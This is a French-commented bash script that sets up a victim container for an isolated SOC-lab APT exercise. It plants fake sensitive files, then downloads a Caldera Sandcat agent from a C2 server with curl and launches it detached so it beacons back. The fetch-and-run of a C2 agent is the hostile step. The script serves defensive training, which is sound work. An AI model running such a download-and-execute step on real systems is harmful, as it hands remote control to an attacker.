#!/usr/bin/env bash
# Préparation de la victime host4 pour le scénario APT.
# À exécuter À L'INTÉRIEUR de host4 (comme scripts/attaque/simulate.sh) :
#
#   docker exec -i secres-soc-host4 bash -s < scripts/attaque/apt-victim-setup.sh
#
# Étapes modélisées :
#   1. dépôt de fausses données « sensibles » (cible de l'exfiltration) ;
#   2. récupération de l'agent Sandcat depuis le serveur C2 distant
#      (= téléchargement de la charge utile du phishing / « malware ») ;
#   3. exécution de l'agent, qui prend contact avec le C2 (Command & Control).
#
# Aucune donnée réelle : contenu factice, laboratoire isolé.
set -euo pipefail

# --- Configuration ---
readonly VICTIM_HOST="host4"
readonly C2_SERVER="http://203.0.113.50:8888"
readonly AGENT_GROUP="red"
readonly DATA_DIR="/opt/donnees-sensibles"
readonly AGENT_PATH="/tmp/sandcat"

refuse() { echo "REFUS : $1" >&2; exit 2; }

# --- Garde-fou : uniquement sur la victime désignée ---
name="$(uname -n)"
[ "$name" = "$VICTIM_HOST" ] \
    || refuse "exécution réservée à $VICTIM_HOST (machine actuelle : $name)."

echo "[1/3] Dépôt des fausses données sensibles dans $DATA_DIR"
mkdir -p "$DATA_DIR"
cat > "$DATA_DIR/clients.csv" <<'EOF'
id,nom,email,iban
1,Donnee Factice,factice1@example.invalid,FR00 0000 0000 0000
2,Donnee Factice,factice2@example.invalid,FR00 1111 1111 1111
EOF
cat > "$DATA_DIR/identifiants.txt" <<'EOF'
# FICHIER FACTICE DE LABORATOIRE - aucune valeur réelle
admin:motdepasse-factice
vpn:cle-factice
EOF
echo "ATTENTION : contenu factice destiné au labo mini-SOC." > "$DATA_DIR/LISEZMOI.txt"

echo "[2/3] Récupération de l'agent depuis le C2 ($C2_SERVER)"
# Modélise l'ouverture d'une pièce jointe de phishing qui télécharge la charge.
curl -s -X POST \
    -H "file:sandcat.go" \
    -H "platform:linux" \
    "$C2_SERVER/file/download" > "$AGENT_PATH"
chmod +x "$AGENT_PATH"
if [ ! -s "$AGENT_PATH" ]; then
    refuse "agent vide : le serveur C2 est-il démarré et joignable depuis host4 ?"
fi

echo "[3/3] Exécution de l'agent (prise de contact avec le C2, groupe '$AGENT_GROUP')"
setsid nohup "$AGENT_PATH" -server "$C2_SERVER" -group "$AGENT_GROUP" \
    > /tmp/sandcat.log 2>&1 &
sleep 2
echo "Agent lancé (PID $!). Journal : /tmp/sandcat.log"
echo "Vérifiez l'enregistrement de l'agent dans l'interface Caldera ou via l'API."
